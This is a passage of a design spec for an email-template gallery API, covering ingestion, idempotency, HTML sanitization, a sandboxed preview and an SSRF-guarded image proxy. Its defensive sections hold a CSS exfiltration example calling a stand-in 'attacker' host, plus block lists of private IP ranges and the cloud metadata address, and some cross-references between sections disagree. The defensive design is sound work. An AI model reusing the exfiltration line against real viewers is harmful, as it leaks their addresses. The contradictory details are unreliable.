    "html": "<!doctype html><html><body><h1>Welcome, {{firstName}}</h1></body></html>",
    "plain_text": "Welcome, {{firstName}}!",
    "variables": [
      { "name": "product",   "required": true,  "example": "Acme" },
      { "name": "firstName", "required": false, "example": "Ada"  }
    ],
    "thumbnail_url": "https://cdn.example.com/templates/5b0f0e6f-4c2a-4a1f-9d3c-7a2b8e1f6c44/versions/3/thumbnail.webp",
    "content_hash": "9c0d7f1e2a4b5c6d7e8f9a0b1c2d3e4f5a6b7c8d9e0f1a2b3c4d5e6f7a8b9c0d",
    "created_at": "2026-12-03T09:14:22Z"
  },
  "version_count": 3
}
```

Note: the raw `html` field here is the **unsanitized** original (stored verbatim). The browser
preview never uses it directly; the detail response also carries `preview_html` (sanitized, §8)
as a sibling field, e.g. `"preview_html": "<!doctype html><html><body>…sanitized…</body></html>"`.
This split keeps the "raw HTML source" tab exact while making the preview safe by construction.

**GET `/api/v1/templates/{slug}/versions`** — version history (metadata only)

Request: `GET /api/v1/templates/welcome-email/versions`

Response (200):

```json
{
  "data": [
    {
      "id": "7d1a9b2c-3e4f-5a6b-7c8d-9e0f1a2b3c4d",
      "version": 3,
      "subject": "Welcome to {{product}}!",
      "content_hash": "9c0d7f1e2a4b5c6d7e8f9a0b1c2d3e4f5a6b7c8d9e0f1a2b3c4d5e6f7a8b9c0d",
      "thumbnail_url": "https://cdn.example.com/templates/5b0f0e6f-4c2a-4a1f-9d3c-7a2b8e1f6c44/versions/3/thumbnail.webp",
      "created_at": "2026-12-03T09:14:22Z",
      "is_current": true
    },
    {
      "id": "2c8e5f1a-0b9d-4e7c-8a3f-1d5e9b7c2a44",
      "version": 2,
      "subject": "Welcome to {{product}}",
      "content_hash": "1a2b3c4d5e6f7a8b9c0d1e2f3a4b5c6d7e8f9a0b1c2d3e4f5a6b7c8d9e0f1a2b",
      "thumbnail_url": "https://cdn.example.com/templates/5b0f0e6f-4c2a-4a1f-9d3c-7a2b8e1f6c44/versions/2/thumbnail.webp",
      "created_at": "2026-11-20T08:30:00Z",
      "is_current": false
    }
  ],
  "pagination": { "next_cursor": null, "has_more": false }
}
```

This list omits `html` and `plain_text` (they are available from
`GET /api/v1/templates/{slug}/versions/{version}`).

**PATCH `/api/v1/templates/{slug}`** — metadata/status only (admin session)

Request:

```
PATCH /api/v1/templates/welcome-email HTTP/1.1
Content-Type: application/json
Cookie: session=<signed admin session cookie>
```

```json
{
  "name": "Welcome Email (2026 refresh)",
  "description": "Updated hero copy for Q1.",
  "category": "onboarding",
  "tags": ["onboarding", "signup", "q1-2026"],
  "status": "active"
}
```

Response (200) — the full detail object, identical shape to `GET /{slug}` (with `current_version`),
so the client can re-render in one round trip.

PATCH semantics: partial update — omitted fields are left unchanged. Allowed fields are exactly
`name`, `description`, `category`, `tags`, `status`. Any of `html`, `subject`, `preheader`,
`plain_text`, `variables`, `slug`, `source_agent` in the body → `400 invalid_request` (the generating
agent owns those; §2.3). `status` accepts `draft`, `active`, or `archived` (all transitions allowed).
`slug` is immutable for the lifetime of a template.

**GET `/api/v1/health`** — readiness

Response (200):

```json
{
  "status": "ok",
  "version": "1.0.0",
  "checks": {
    "database": "ok",
    "object_storage": "ok"
  },
  "time": "2026-12-03T09:15:00Z"
}
```

Returns `200` when both `database` and `object_storage` ping successfully; `503` with the same
shape (failing check set to `"degraded"`) otherwise. `GET /api/v1/health/live` always returns `200`
with `{"status":"ok"}` while the process is up, regardless of dependencies.

### Amendment log

- **Pagination + filters ratified against `UX-Specs/00-UX-Flow.md`.** `GET /api/v1/templates` now
  accepts `source_agent` (repeatable, OR) and `sort` (`updated_at` | `created_at` | `name`, default
  `updated_at desc`); §6.1.
- The list default changed from cursor-only to **page + size** with an exact `total`, so the gallery
  can render "N templates", numbered pages, and shareable `?page=3` URLs; §6.4.
- Keyset cursors are retained as the documented **upgrade path** for `/templates` above **10,000**
  rows, and remain the mechanism for `/versions` (unchanged); §6.4.
- §6.7 examples updated to the new envelope. The `source_agent` filter activates the §5.2
  `idx_email_template_source_agent` index (previously marked "reserved").
- §6.1/§6.3 updated for the §8.3 image proxy: the proxy endpoint now returns the §6.2 error envelope
  on guard failure (not a `200` placeholder), and `bad_gateway` (502) / `gateway_timeout` (504) joined
  the error-code table; `invalid_request`, `forbidden`, `payload_too_large`, and
  `unsupported_media_type` now also document their proxy uses.
- No §15 Open Questions are settled by this amendment.

---

## 7. Ingestion Flow

### 7.1 Sequence diagram

```mermaid
sequenceDiagram
    autonumber
    participant A as Agent
    participant API as API (Fastify)
    participant DB as PostgreSQL
    participant W as Thumbnail Worker
    participant S as Object Storage

    A->>API: POST /api/v1/templates<br/>(X-Api-Key, Idempotency-Key, payload)
    API->>API: validate schema + size caps
    API->>API: authenticate key -> source_agent
    API->>API: compute content_hash = sha256(html + "\n" + subject)
    API->>DB: BEGIN
    API->>DB: SELECT ingest_event by (source_agent, idem_key)
    alt idempotency key already seen
        API->>DB: return stored result + replayed=true
    else new key
        API->>DB: SELECT email_template ... FOR UPDATE by slug
        alt slug missing
            API->>DB: INSERT email_template (status=draft)
        else slug exists
            API->>DB: lock existing row
        end
        API->>DB: SELECT version by (template_id, content_hash)
        alt same content already published
            API->>DB: touch updated_at, current_version_id; outcome=deduplicated
        else new content
            API->>DB: version = MAX(version)+1; INSERT template_version
            API->>DB: UPDATE email_template current_version_id, search_tsv, updated_at
            API->>DB: INSERT thumbnail_job (outbox)
        end
        API->>DB: INSERT ingest_event (outcome)
        API->>DB: COMMIT
    end
    API-->>A: 201/200 {template_id, version, url, replayed}
    Note over W,S: async, after commit
    W->>DB: claim pending thumbnail_job (FOR UPDATE SKIP LOCKED)
    W->>W: sanitize + render in headless Chromium
    W->>S: PUT thumbnail.webp
    W->>DB: UPDATE template_version.thumbnail_url; job=done
```

### 7.2 Numbered steps

1. **Authenticate.** Validate `X-Api-Key`: hash it, look up `api_key` by `key_hash`, reject unless
   `status='active'` and scope `templates:write` present. The row's `source_agent` becomes the
   request's agent identity. Record `last_used_at`.
2. **Validate.** JSON Schema validation (§13) + size caps (§9). `Content-Type` must be
   `application/json`. Missing/malformed `Idempotency-Key` (must be a UUID v4) → `400`.
3. **Derive `content_hash`** server-side:
   `content_hash = hex(sha256(utf8(html) + "\n" + utf8(subject)))`. The client never supplies it.
4. **Begin transaction.** Open one transaction that spans steps 5–10.
5. **Replay probe.** `SELECT` from `ingest_event` by `(source_agent, idempotency_key)`.
   - Found → **replay**: return the stored result (`template_id`, `version`, `url`) with
     `replayed=true` and `200`. Roll back; no writes. The response is byte-for-byte equivalent to
     the original except `replayed`.
6. **Lock the slug.** `SELECT … FROM email_template WHERE slug=$1 FOR UPDATE`.
   - Missing → `INSERT` a new `email_template` with `status='draft'`, then lock the inserted row.
   - Two concurrent creates for the same slug: one transaction wins the lock; the second blocks,
     then sees the row on re-check (Postgres re-evaluates after the lock is released). The final
     backstop is `UNIQUE (slug)` — on violation the transaction retries once; a persistent slug
     collision with different first content maps to `409 conflict`.
7. **Deduplicate by content.** `SELECT` from `template_version` by `(template_id, content_hash)`.
   - Found → **same content, no new version**: update `updated_at` and (if it changed)
     `current_version_id`; set `outcome='deduplicated'`; return the *existing* version number.
     This also covers "same content published again under a *different* idempotency key".
8. **Allocate version.** `version = COALESCE(MAX(version), 0) + 1` within the locked template.
9. **Insert version + update template + enqueue thumbnail** in the same transaction:
   `INSERT template_version`; `UPDATE email_template` (`current_version_id`, `search_tsv`,
   `updated_at`); `INSERT thumbnail_job (version_id, status='pending')` (transactional outbox).
10. **Insert audit row.** `INSERT ingest_event` with `outcome='created_version'`,
    `payload_bytes = byte length of the raw JSON body`, `version_id` = the new version.
11. **Commit.** Only now is the version visible and the outbox job durable.
12. **Return** `201` with `{template_id, version, url, thumbnail_url:null, replayed:false}`.
    The thumbnail renders later, out-of-band (§9).

### 7.3 Idempotency algorithm — precise spec

- **What `content_hash` covers.** The UTF-8 bytes of `html` and `subject`, in the exact order
  `html`, then `\n`, then `subject`. `preheader`, `plain_text`, `variables`, and metadata are
  **not** part of the hash (they are versioned but do not define content identity). Changing only
  `variables` therefore produces a **new version**.
- **Replay (same `source_agent` + same key).** Returns the original result with no new version and
  no new `ingest_event` row (the unique constraint `(source_agent, idempotency_key)` makes the
  second insert a no-op; the probe in step 5 short-circuits before that).
- **Same slug, same content, different key.** Deduplicated by `(template_id, content_hash)`; no new
  version; a *new* `ingest_event` row records the new key with `outcome='deduplicated'`.
- **Same slug, different content.** New immutable version `N+1`; `current_version_id` moves to it.
- **Transaction boundaries.** Steps 5–10 are one transaction. The thumbnail render is **outside**
  the transaction (outbox job read after commit), so ingest latency is independent of render time.
- **Race handling.** `SELECT … FOR UPDATE` on the slug serializes concurrent writes for one slug.
  The three unique constraints — `(slug)`, `(template_id, content_hash)`, `(template_id, version)`,
  and `(source_agent, idempotency_key)` — are the correctness backstop: any concurrent violation
  triggers exactly one transaction retry; if it still violates, the request returns `409 conflict`
  (slug) or replays the stored result (idempotency).

---

## 8. Preview Rendering & Safety

Untrusted agent HTML is treated as hostile. The invariant: **agent HTML never executes in the app
origin, and the browser never fetches a URL the agent chose, live, from the viewer's machine.**

### 8.1 Sanitization (ingest-time, stored as `preview_html`)

A deterministic, idempotent pipeline runs over `html` at ingest and produces `preview_html` (cached
on the version row or derived deterministically at read time — implementation choice, behavior
identical either way). Library: `sanitize-html@2.x` with an explicit allowlist.

| Element / attribute | Policy |
|---|---|
| `<script>`, `<noscript>`, `<iframe>`, `<object>`, `<embed>`, `<link>`, `<meta http-equiv=refresh>`, `<form>`, `<input>`, `<button>` | **Strip entirely** (element removed, children dropped for script-bearing containers) |
| `on*` event attributes (`onclick`, `onload`, …) | **Strip** (all of them) |
| `href`/`src` with `javascript:`, `vbscript:`, `data:text/html`, `data:image/svg+xml` | **Strip the attribute** |
| `<style>` blocks and `style=` attributes | **Keep** (email HTML depends on inline styles), but rewrite `url(...)` and `@import` (below) |
| `<img src>` | **Keep**, but rewrite `src` to the proxy endpoint URL (§8.3) |
| Structural tags: `table`, `tr`, `td`, `div`, `p`, `h1`–`h6`, `span`, `a`, `img`, `ul/ol/li`, `hr`, `br`, `strong`, `em`, `u`, `s` | **Allow** |
| All other tags and attributes | **Strip** (default-deny) |

CSS hardening: every `url(...)` reference and `@import` inside kept `<style>`/`style=` is rewritten at
ingest to the proxy endpoint URL (§8.3) — the proxy fetches the target live at preview time, never at
ingest — and unresolvable or disallowed URLs are replaced with `none`. This kills CSS-based IP
exfiltration (`background: url(https://attacker/log?ip=…)`) and `@import` SSRF without breaking
table/inline-styled email layouts.

### 8.2 Sandboxed preview

The detail page renders the template inside:

```html
<iframe
  sandbox=""
  srcdoc="<!doctype html>…sanitized preview_html…"
  referrerpolicy="no-referrer"
  loading="lazy"
  title="Template preview">
</iframe>
```

- `sandbox=""` (empty) locks **everything**: no scripts, no forms, no top-level navigation, no
  popups, and — critically — **no `allow-same-origin`**, so the `srcdoc` document gets a unique
  *opaque origin*. It cannot read cookies, `localStorage`, or the app's DOM.
- `srcdoc` (not a URL) means the iframe never issues a network navigation; the only subresources it
  can load are the proxied `img`/CSS URLs already rewritten to the proxy endpoint (§8.3).
- `referrerpolicy="no-referrer"` prevents leaking the app URL to any third party.
- The sanitized document also carries an injected CSP meta tag as defense-in-depth:
  `<meta http-equiv="Content-Security-Policy" content="default-src 'none'; style-src 'unsafe-inline'; img-src 'self' data:; base-uri 'none'; form-action 'none'">`.
  `img-src 'self'` matches the same-origin proxy path (`/api/v1/preview/image`) that every remote
  image is rewritten to, so proxied images render inside the `sandbox=""` srcdoc iframe
  (browser-verified); no third-party origin appears in the policy.

App-origin CSP (delivered on the SPA's HTML): `default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self' https://cdn.example.com data:; frame-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'none';`.

### 8.3 Image proxy (SSRF/leakage control)

Remote images are never fetched by the viewer's browser. The sanitizer rewrites every remote
`img src` (and CSS `url(...)`) to the proxy endpoint on our own origin; the proxy performs the one
and only server-side fetch of an agent-chosen URL, guarded end to end (ADR 0004 D1).

**Endpoint.** `GET /api/v1/preview/image?u=<url>` — public (no auth), same as other reads. `u` is the
URL-encoded original image URL.

**Guard list (default-deny, applied in order, re-applied after every redirect):**

1. **Scheme allowlist** — `https` only; `http` is permitted only when `ALLOW_INSECURE_PROXY=true`
   (local dev), never in production.
2. **DNS resolve, then refuse private/reserved ranges** — resolve the hostname first and refuse any
   resolved address in loopback (`127.0.0.0/8`, `::1`), RFC1918 (`10.0.0.0/8`, `172.16.0.0/12`,
   `192.168.0.0/16`), CGNAT `100.64.0.0/10`, link-local (`169.254.0.0/16`, `fe80::/10`),
   unique-local (`fc00::/7`), `0.0.0.0/8`, multicast/reserved/broadcast (`224.0.0.0/4` and above), and
   the cloud metadata endpoint `169.254.169.254`. IPv4 addresses carried inside IPv6 are judged by the
   embedded IPv4 address: IPv4-mapped `::ffff:a.b.c.d`, deprecated IPv4-compatible `::a.b.c.d`, and
   NAT64 `64:ff9b::/96`. The check runs against every address the name resolves to, not just the first.
3. **Redirect policy** — at most **one hop**, and each hop is re-validated (scheme + resolved IP)
   before it is followed. Redirects are not followed blindly.
4. **Timeouts** — connect timeout **3 s**, total request budget **5 s**.
5. **Size cap** — response body **5 MB**; the connection is aborted past the cap.
6. **Content type** — the response `Content-Type` must match **`image/*`**; anything else is refused.

**Cache.** Fetched bytes are hashed and stored content-addressed: cache key = `sha256(fetched bytes)`
→ `assets/{sha256}` (§9.1). The key is **never derived from the URL** — identical bytes dedupe across
templates and URLs, and no agent-supplied string ever becomes a path component. A short in-memory
`u → sha256` memo (TTL 5 min, per process) lets a repeat request serve from storage without
re-fetching; the stored object itself is immutable.

**Failure behaviour.** Guard refusals return the standard §6.2 error envelope — never a `200`
placeholder — with a distinct code per failure class, all logged server-side (rate-limited) for
diagnostics:

- `400 invalid_request` — `u` missing/malformed, non-`http(s)` scheme, embedded credentials, or no host (guards 1–2).
- `403 forbidden` — any resolved address (or IP literal) is private/reserved (guard 3).
- `502 bad_gateway` — hostname did not resolve, more than one redirect, a redirect without/invalid `Location`, or the fetch otherwise failed (guard 4).
- `504 gateway_timeout` — the 3 s connect or 5 s total budget elapsed (guard 5).
- `413 payload_too_large` — body exceeds 5 MB (guard 6).
- `415 unsupported_media_type` — response `Content-Type` is not `image/*` (guard 7).

The proxy never emits an HTML error page — the response is always JSON, so nothing about the failure
is reflected into the iframe document, and the preview `<img>` renders an empty slot rather than the
remote bytes.

**Response headers.**

- `Content-Type`: the fetched image's `Content-Type` (served as-is; the proxy never re-encodes).
- `Cache-Control: public, max-age=86400, immutable` (bytes are content-addressed and immutable).
- `X-Content-Type-Options: nosniff`.
- **No `Set-Cookie`** — the proxy forwards no request cookies and sets none; the browser's cookie jar
  is never touched by the proxied fetch.

Result: the viewer's browser only ever contacts our own origin — no tracking pixels, no third-party
cookie, no SSRF from the browser's privileged position.

### 8.4 Origin decision

Preview uses **`srcdoc` + opaque origin** (same-origin to the app), *not* a separate subdomain.
Rationale: an opaque origin already isolates cookies/storage/DOM from the app, which is the actual
threat; a separate `preview.example.com` origin would add DNS/TLS/ops for no additional isolation
given `sandbox=""`. (A dedicated subdomain is documented as an optional hardening step, not required
for v1.)

### 8.5 Raw HTML source tab

The "raw HTML" tab shows `html` verbatim via `<textarea readonly>` or a highlighted code block — as
*text*, never parsed as a document, so it cannot execute. Export (§6) serves the same verbatim bytes
as a `.html` download; the file is explicitly a download attachment, not rendered by the gallery.

### Amendment log

- §8.3 replaced the Phase-1 ingest-time WebP proxy with the ADR 0004 D1 **live** proxy contract
  (`GET /api/v1/preview/image?u=<url>`, scheme/IP/redirect guards, 3 s/5 s timeouts, 5 MB cap,
  `image/*` only, sha256 cache key, placeholder-on-failure, header set).
- §8.1/§8.2 updated to match: `<img src>`/CSS `url(...)` now rewrite to the proxy endpoint on our own
  origin (fetched live at preview time, not at ingest), and the iframe CSP `img-src`/`font-src` point
  at `gallery.example.com` instead of `cdn.example.com`.
- §8.3 reconciled with the shipped proxy: guard refusals now return the §6.2 error envelope with
  distinct codes (`400 invalid_request`, `403 forbidden`, `502 bad_gateway`, `504 gateway_timeout`,
  `413 payload_too_large`, `415 unsupported_media_type`) instead of `200` + 1×1 placeholder;
  `Cache-Control` corrected to `public, max-age=86400, immutable`; guard list completed with
  `fe80::/10` (IPv6 link-local), `100.64.0.0/10` (CGNAT), multicast/reserved/broadcast, and the
  IPv4-mapped / IPv4-compatible / NAT64 IPv6 encodings.
- §8.2 iframe CSP corrected to the shipped `img-src 'self' data:` (the proxy path is same-origin, so
  `'self'` matches inside the `sandbox=""` srcdoc iframe) and the obsolete `font-src` directive removed.

---

## 9. Storage & Thumbnails

### 9.1 Bucket layout & key scheme

One bucket per environment (`tg-assets-prod`, `tg-assets-dev`). Keys are generated server-side from
server-owned identifiers — **never** from user/agent-supplied strings (no path-traversal surface).

| Kind | Key | Content-Type |
|---|---|---|
| Thumbnail | `templates/{template_id}/versions/{version}/thumbnail.webp` | `image/webp` |
| Proxied inline image | `assets/{sha256}` | original fetched `Content-Type` (e.g. `image/png`) |

- `{template_id}` = version row's `template_id` UUID, `{version}` = integer version number.
- `{sha256}` = hex SHA-256 of the downloaded image bytes (content-addressed → immutable, dedupes
  repeated images across templates, cacheable forever).
- `thumbnail_url` stored in `template_version` points at the CDN form
  `https://cdn.example.com/templates/{template_id}/versions/{version}/thumbnail.webp`.

### 9.2 Size limits

| Item | Limit |
|---|---|
| POST body (total) | 1 MB |
| `html` field | 512 KB |
| `subject` / `preheader` | 200 chars each |
| `name` | 200 chars; `description` 2,000 chars |
| `slug` | 64 chars |
| `tags` | ≤ 20 tags, ≤ 40 chars each |
| `variables` | ≤ 50 entries |
| Proxied image download | ≤ 5 MB per image, served as fetched (no re-encode; cap enforced by the proxy, §8.3) |
| Thumbnail output | ≤ 200 KB WebP (quality dialed down to fit) |

### 9.3 Thumbnail production (worker-only, D3)

Thumbnails are computed **only** in the worker process, never in the API. The pipeline is gated by
`THUMBNAILS` (default `off` locally); when off, every code path degrades to the monogram placeholder.

1. **Claim.** The worker polls `thumbnail_job` and claims pending rows atomically via
   `SELECT … WHERE status='pending' ORDER BY created_at FOR UPDATE SKIP LOCKED LIMIT $N`, setting
   `status='running'` and `claimed_at=now()`. Bounded concurrency (default 2 renders in parallel).
2. **Render.** Load the version's sanitized `preview_html` and render it in headless Chromium
   (Playwright) at a **1200×900** viewport, scripts disabled (`javaScriptEnabled: false`), network
   requests to non-own-origin hosts blocked.
3. **Encode.** Encode **WebP** (quality 80), targeting ≤ 200 KB (quality dialed down to fit).
4. **Store.** `PUT` the bytes to the thumbnail key
   `templates/{template_id}/versions/{version}/thumbnail.webp` (§9.1).
5. **Update + delete.** `UPDATE template_version SET thumbnail_url = '<cdn url>'`; if this version is
   the template's `current_version_id`, also set `email_template.thumbnail_state = 'ready'`; then
   **DELETE the job row** (a successful job leaves the outbox, keeping it bounded).
6. **Failure path.** On crash, timeout, empty render, or storage error: increment `attempts` and retry
   up to **3 attempts** with backoff (2 s, 4 s, 8 s). If all fail, mark the job `failed` (kept for
   diagnosis) and, when this is the current version, set `email_template.thumbnail_state = 'failed'`;
   `thumbnail_url` stays `NULL`. The gallery shows the neutral placeholder.

**Invariant: publish never waits on a thumbnail.** The outbox insert and the render are on opposite
sides of the ingest commit (§7.2 step 9 vs. the post-commit worker poll), so a template publishes
successfully with `thumbnail_url = null` — and with no job at all when `THUMBNAILS=off`.

**Migration note** (additive, not a §5 rewrite): `email_template.thumbnail_state`
`text NOT NULL DEFAULT 'pending'` (`pending | ready | failed`), applied by a forward migration before
the worker ships; a new publish resets it to `pending`.

### Amendment log

- §9.3 rewritten as the ADR 0004 D3 worker-only pipeline (claim → render 1200×900 → WebP → store →
  update version row → delete job), `THUMBNAILS` gate, 3-retry failure path marking
  `email_template.thumbnail_state='failed'`, and the publish-never-waits invariant.
- §9.1/§9.2 aligned: proxied images are stored at `assets/{sha256}` with their original
  `Content-Type` (no re-encode), matching the live proxy in §8.3.

---

## 10. Security Model

### 10.1 API keys

- **Format.** `tg_` + 43 characters of unpadded base64url encoding 32 random bytes (256-bit CSPRNG,
  `crypto.randomBytes(32)`). Example (illustrative placeholder — not a real key):
  `tg_AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA`. Regex for display validation:
  `^tg_[A-Za-z0-9_-]{43}$`.
- **Hashing.** The DB stores only `key_hash = hex(sha256(raw_key))` plus `key_prefix` (the 8 chars
  after `tg_`) for display. Auth hashes the presented key and looks up by `key_hash` (indexed).
  SHA-256 is sufficient here because the key is a 256-bit random token, not a low-entropy password.
- **Rotation.** Generate a new key for the same agent, keep the old key `active` during an overlap
  window (default 7 days) so the agent can migrate without a publish gap, then set
  `status='revoked'`, `revoked_at=now()`. The raw key is shown **exactly once** at creation; only
  the prefix is ever displayed afterward.
- **Scopes.** v1 ships one scope `templates:write`. The `scopes text[]` column reserves room for
  `templates:read` and future granular scopes without a schema change.

### 10.2 Secret handling

- API keys and the admin session secret live in environment variables / a secrets manager (e.g.
  `sops`-encrypted `.env` or the platform's secret store), never in code, the repo, or logs.
- The `X-Api-Key` header value is **redacted** from all log output (pino redact path). No key or
  hash is ever returned by the API.

### 10.3 Input validation & size caps

- Every endpoint validates against a JSON Schema (`ajv`, Fastify's `schema` option): unknown
  top-level fields are ignored (forward compatibility), known fields are strictly typed and
  length-checked per §9.2. The publish payload schema is published in §13.
- `slug` must match `^[a-z0-9][a-z0-9-]{0,63}[a-z0-9]$` (also a DB CHECK). `variables` validated
  against §5.3. All caps return `400 invalid_request` or `413 payload_too_large`.

### 10.4 SSRF / path-traversal from template HTML

- **No live outbound fetch at serve time.** The browser never contacts an agent-chosen host; the
  only external requests are to the CDN (proxied, content-addressed assets). This removes the
  viewer-side SSRF/leakage vector entirely.
- **Ingest-time proxy fetch** (the one server-side outbound call) enforces the allowlist in §8.3:
  scheme, resolved-IP blocklist (private/link-local/loopback/reserved), redirect cap, timeout, size
  cap, MIME sniffing.
- **Path traversal.** No user/agent string is ever used in a filesystem path or object key — keys
  are `{uuid}/{int}` and `{sha256}`. Slug is used only in DB equality lookups, never in paths.

### 10.5 Audit trail

- Agent writes: `ingest_event` records every publish attempt with `source_agent`,
  `idempotency_key`, `template_id`, `version_id`, `payload_bytes`, `outcome`, `received_at`.
- Admin actions: `audit_log` records curation edits and key rotations with `actor`, `action`,
  `target`, and a `detail` JSON diff. `audit_log` is append-only (no UPDATE/DELETE grants to the
  app role).

### 10.6 Admin session model

- v1 single admin: email + password, hashed with **argon2id** (recommended params
  `m=65536, t=3, p=4`). Login is rate-limited and locks after 5 failed attempts for 15 minutes.
- Session: signed, encrypted cookie via `@fastify/secure-session` (`HttpOnly`, `Secure`,
  `SameSite=Lax`, 24 h expiry, sliding renewal). No server-side session store in v1. Future IdP
  (OIDC) can replace this without touching the rest of the model.
- The admin session grants only `PATCH` and admin ops; it cannot be used to publish (that is the
  agent API-key path), keeping the two surfaces separate.

---

## 11. Deployment & Scaling Path

### 11.1 v1 topology (single VM + docker-compose, D5)

One VM (4 vCPU / 8 GB) runs **six** Compose services behind Caddy (ADR 0004 D5):

| Service | Role | State | Ports (host) | Healthcheck |
|---|---|---|---|---|
| `caddy` | TLS termination; reverse proxy (`/api/*` → `api`, `/` → `web`) | stateless | `443`, `80` | HTTP 200 on a probe route |
| `api` | Fastify JSON API | stateless | — (internal) | `GET /api/v1/health` → `200` |
| `worker` | Thumbnail renderer (Playwright + Chromium) | stateless (state lives in the Postgres outbox) | — (internal) | process-liveness probe |
| `web` | Static React SPA build (static server) | stateless | — (internal) | HTTP 200 on `/` |
| `postgres` | PostgreSQL 16 — data, outbox, FTS | **stateful** (volume `pgdata`) | `5432` (dev only) | `pg_isready` |
| `minio` | S3-compatible object storage (dev) | **stateful** (volume `miniodata`) | `9000`/`9001` (dev only) | `/minio/health/live` |

- **Stateless**: `caddy`, `api`, `worker`, `web` — no named volumes; any instance is replaceable.
- **Stateful**: `postgres` (`pgdata`), `minio` (`miniodata`) — the only two things whose loss is a
  data-loss event. Both are backed up (§12.4).
- `api` and `worker` share one image (different entrypoints); the worker image is the only place
  Chromium exists. `web` is a static-asset image built by CI.

**Boot & migration.** `api` runs migrations at startup before serving:
`node-pg-migrate up && node dist/server.js`. Readiness stays `503` until migrations pass and the
health check is green, so Caddy never routes traffic to a half-migrated instance. (The old manual
`docker compose run --rm api node-pg-migrate up` step is replaced by this entrypoint.)

First-deploy recipe:

1. Provision the VM; DNS `gallery.example.com` → VM IP.
2. Copy `sops`-decrypted `.env` (DB password, `ADMIN_*`, MinIO keys) to the host.
3. `docker compose up -d postgres minio caddy` → wait healthy.
4. `docker compose up -d api worker web` (api self-migrates at boot).
5. `curl -f https://gallery.example.com/api/v1/health` → `200`; create the first API key and run the
   §13 smoke test.

**Backups.** Postgres nightly `pg_dump` + WAL archiving for PITR (§12.4); MinIO bucket versioning. In
production both are replaced by managed services (below).

**Managed-Postgres / R2 swap.** `postgres` and `minio` are containers only for v1 dev/self-host. For
production, drop those two services (and their volumes) and point the app at managed services — a
code-free, config-only swap:

- `postgres` → managed Postgres: set `DATABASE_URL`, remove the `postgres` service + `pgdata` volume;
  PITR becomes the provider's job.
- `minio` → Cloudflare R2: set `STORAGE_DRIVER=s3` plus `S3_ENDPOINT`/`S3_*` credentials, remove the
  `minio` service + `miniodata` volume; bucket versioning + replication become the provider's job.

`caddy`, `api`, `worker`, and `web` are unchanged — only environment variables differ.

### 11.2 Ordered scaling path

**To 10× load** (order matters):

1. Run **2–4 API replicas** behind Caddy (or a LB). The API is stateless; only the per-process
   rate-limit counter needs attention next.
2. Move rate limiting to a **shared counter** (Redis or Postgres atomic increments) so the limit is
   global across replicas.
3. Add a **Postgres read replica**; route list/detail reads to it, writes stay on the primary.
4. Serve **thumbnails + static entirely via CDN/R2** (already the design); confirm `Cache-Control:
   immutable` on content-addressed assets so the origin sees near-zero egress.
5. **Autoscale the worker** if render throughput is the bottleneck (multiple workers, each claiming
   jobs with `FOR UPDATE SKIP LOCKED`).

**To 100× load:**

6. Introduce **PgBouncer** in front of Postgres for connection pooling; size pools per role.
7. Replace FTS with **Meilisearch** (or Elasticsearch) fed by the outbox, when tsvector latency/
   relevance stops meeting the search SLO.
8. **Shard/partition by `tenant_id`** once multi-tenancy lands (§5); the column is already on every
   table. Partition `ingest_event` and `template_version` by time where growth is unbounded.
9. Add **queue-based backpressure**: the outbox already decouples ingest from rendering; add a
   bounded claim rate and dead-letter handling so a render storm can't wedge the DB.
10. Regional CDN + storage replication for global read latency.

### 11.3 Cost-driver notes

- **Headless Chromium CPU** is the dominant variable cost (each render is ~100–300 ms of CPU);
  bounded by worker concurrency, not by ingest volume. Cap render concurrency, not template count.
- **Postgres storage** grows with `html` text + version history (immutable versions accumulate);
  plan for version-count growth, archive via table partitioning at 100×.
- **Egress** is the hidden killer for image-heavy galleries — mitigated by R2 (zero egress) + CDN
  caching of immutable, content-addressed assets.
- **Object storage** cost is proportional to thumbnail + proxied-image bytes, both capped (§9.2).

### Amendment log

- §11.1 rewritten to the ADR 0004 D5 six-service Compose topology (`caddy`, `api`, `worker`, `web`,
  `postgres`, `minio`), with the stateless/stateful split, ports, healthchecks, migration-at-boot, and
  the managed-Postgres/R2 swap notes.

---

## 12. Observability & Operations

### 12.1 Logs

Structured JSON via `pino`. Every request line carries: `request_id`, `method`, `path`, `status`,
`duration_ms`, `api_key_prefix` (never the key), `source_agent`, `tenant_id`, and `error` (stack on
5xx). Secrets redacted centrally. Logs ship to a collector (e.g. Loki or the platform log sink).

### 12.2 Metrics

`prom-client` exposes `/metrics` (scraped by Prometheus, gated to the admin network). Key metrics:

- `http_requests_total{method,path,status}` and `http_request_duration_seconds` (histogram).
- `ingest_requests_total{outcome}` and `ingest_duration_seconds` — publish health.
- `thumbnail_render_duration_seconds`, `thumbnail_failures_total`, `thumbnail_queue_depth` — render
  health and backlog.
- `db_pool_available`, `db_pool_used`, `db_query_duration_seconds` — DB saturation.
- `rate_limit_hits_total` — abuse signal.

### 12.3 Health checks

- `GET /api/v1/health/live` — liveness (process up; load balancer keeps the pod).
- `GET /api/v1/health` — readiness (DB ping + object-storage HEAD); failing → 503, instance pulled
  from rotation. Readiness is what the LB and the deploy script gate on.

### 12.4 Backups

- **Postgres**: nightly `pg_dump` to object storage (retained 30 days) **plus** WAL archiving with
  point-in-time recovery (`pgbackrest` or managed-Postgres PITR). The WAL stream is the real
  safety net; the dump is a convenience.
- **Object storage**: bucket versioning enabled + cross-region replication (R2) so a bad overwrite
  or region outage is recoverable.
- **Config/secrets**: `sops`-encrypted files committed to the repo (or the platform secret store).

### 12.5 Restore drill (run quarterly, ≤ 2 h)

1. Spin up a fresh Postgres from the latest dump; replay WAL to a chosen point in time.
2. Verify row counts: `email_template`, `template_version`, `ingest_event`, `api_key` match the
   backup manifest.
3. Restore object storage from versioning/replication; spot-check 10 thumbnail URLs resolve.
4. Point a staging API instance at the restored DB/storage; run the §13 curl smoke test + a
   browse/search smoke test.
5. Record the RTO/RPO actually achieved and adjust the runbook.

---

## 13. Integration Contract for a Template-Producing Agent

Everything an agent author needs, in one place. The API base URL is
`https://gallery.example.com/api/v1`.

### 13.1 Publish payload JSON Schema (draft 2020-12)

```json
{
  "$schema": "https://json-schema.org/draft/2020-12/schema",
  "$id": "https://gallery.example.com/schemas/template-publish-v1.json",
  "title": "TemplatePublish",
  "type": "object",
  "additionalProperties": false,
  "required": ["slug", "name", "subject", "html"],
  "properties": {
    "slug":        { "type": "string", "pattern": "^[a-z0-9][a-z0-9-]{0,63}[a-z0-9]$" },
